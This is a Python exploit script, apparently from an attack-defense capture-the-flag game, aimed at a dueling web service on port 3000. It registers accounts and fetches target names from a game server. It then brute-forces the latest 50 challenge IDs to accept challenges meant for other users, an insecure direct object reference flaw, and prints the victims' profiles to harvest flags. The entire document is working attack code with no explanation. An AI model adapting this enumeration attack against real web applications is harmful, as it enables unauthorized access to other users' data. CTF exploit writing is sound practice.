#!/usr/bin/env python3

import re
import sys
import bs4
import requests
import random
import string

HOST = sys.argv[1]
BASE_URL = f'http://{HOST}:3000'


def random_string(length: int = 16):
    return ''.join(random.choice(string.ascii_letters) for _ in range(length))


# Register real user and dummy user
username = random_string()
session = requests.Session()
session.post(
    f"{BASE_URL}/auth/register",
    data={
        "username": username,
        "password": username,
        "strategy": "",
        "attack": 100,
        "defense": 0,
    },
)

dummy_opponent = random_string()
dummy_session = requests.Session()
dummy_session.post(
    f"{BASE_URL}/auth/register",
    data={
        "username": dummy_opponent,
        "password": dummy_opponent,
        "strategy": "",
        "attack": 10,
        "defense": 10,
    },
)

# Challenge users with flags to a duel
attack_data = requests.get("http://10.10.10.10/api/client/attack_data").json()["duels"][HOST]
for checker in attack_data:
    session.post(f"{BASE_URL}/challenge/send", params={
        "username": checker,
    })

# Challenge dummy to a duel and get latest challenge id
session.post(f"{BASE_URL}/challenge/send", params={
    "username": dummy_opponent,
})
dummy_opponent_profile = dummy_session.get(BASE_URL).text
soup = bs4.BeautifulSoup(dummy_opponent_profile)
challenge = soup.find(string=re.compile("challenged you to a duel. You can"))
challenge_id_search = re.search(
    r"#accept-(?P<id>[a-zA-Z0-9\-_\.:\[\]\+\=]+)",
    challenge.next["onclick"] # type: ignore
)
assert challenge_id_search is not None
challenge_id = int(challenge_id_search.group("id"))

# Go backward from latest challenge ID and try to accept all of the challenges
for i in range(challenge_id, max(challenge_id - 50, 0), -1):
    session.post(f"{BASE_URL}/challenge/accept", params={"challengeId": i})

# Check profiles of users for the flags
for checker in attack_data:
    resp = session.get(f"{BASE_URL}/profile", params={"username": checker})
    print(resp.text)
